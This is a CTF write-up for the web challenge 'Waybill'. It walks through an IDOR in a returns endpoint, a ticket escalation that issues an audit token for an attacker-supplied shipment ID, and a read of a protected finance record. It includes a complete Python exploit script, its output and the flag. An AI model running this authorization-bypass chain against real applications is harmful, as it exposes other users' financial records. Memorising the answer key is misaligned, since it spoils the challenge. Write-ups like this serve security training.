---
title: "Waybill"
ctf: "RxR CTF"
date: 2026-11-27
category: web
difficulty: medium
points: 100
flag_format: "RxR{...}"
author: "Buffy"
---

# Waybill

## Summary

Waybill's return lookup exposes internal return records (IDOR), leaking a protected settlement record reference and internal shipment ID. Escalating a support ticket with that internal shipment ID issues a dispute audit token, which authorizes reading the protected internal settlement record containing the flag.

## Solution

### Step 1: Discover internal settlement reference

Logged in as `redx@waybill.io`, the returns lookup endpoint allows querying arbitrary return numbers. `RET-0003` belongs to `cust_internal_sys` and leaks:

- `linked_financial_ref: finrec_settle_099`
- `shipment_id: ship_int_fin_099`

### Step 2: Escalate ticket to obtain audit token

Escalate an existing customer ticket via `POST /api/tickets/{id}/escalate` with `shipment_id=ship_int_fin_099`. The escalated ticket response includes `refund_audit_token`.

### Step 3: Retrieve protected settlement record

Use the token as `X-Audit-Token` against `GET /api/finance/records/finrec_settle_099`. The record's `internal_notes` contains the flag.

```python
#!/usr/bin/env python3
import sys, requests

base = sys.argv[1].rstrip("/")
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"

# Login
s.post(f"{base}/api/auth/login", json={"email": "redx@waybill.io", "password": "RedX2026!"}, timeout=30).raise_for_status()

# Leak internal settlement reference via return lookup
ret = s.get(f"{base}/api/returns/number/RET-0003", timeout=30).json()["return"]
record_id = ret["linked_financial_ref"]
shipment_id = ret["shipment_id"]
print(f"[+] record={record_id} shipment={shipment_id}")

# Escalate own ticket with internal shipment to get audit token
tickets = s.get(f"{base}/api/tickets/", timeout=30).json()["tickets"]
tkt = tickets[0]
esc = s.post(f"{base}/api/tickets/{tkt['id']}/escalate", json={
    "reason": "Settlement discrepancy requires financial dispute review",
    "shipment_id": shipment_id,
}, timeout=30).json()["ticket"]
token = esc["refund_audit_token"]
print(f"[+] audit_token={token[:24]}...")

# Read protected settlement record
rec = s.get(f"{base}/api/finance/records/{record_id}",
            headers={"X-Audit-Token": token}, timeout=30).json()["record"]
print(rec["internal_notes"])
```

```console
$ python3 solve.py https://95b6420a-a2b2-4405-9d77-852121ddeabf.redx.site
[+] record=finrec_settle_099 shipment=ship_int_fin_099
[+] audit_token=KdMoVvlSv02ZxZ0XcWrk49q...
Settlement approved by Finance Director. Authorization code: RxR{95a418f3-6146-40e7-a4af-a1d9183e1438}
```

## Flag

```
RxR{95a418f3-6146-40e7-a4af-a1d9183e1438}
```

## Notes

- Root causes: return lookup lacks proper ownership/tenant checks (exposes internal return metadata), and ticket escalation issues an audit token for attacker-supplied internal shipment references.
- The settlement record itself is properly gated by `X-Audit-Token`, but the token issuance is reachable through the escalated cross-reference.
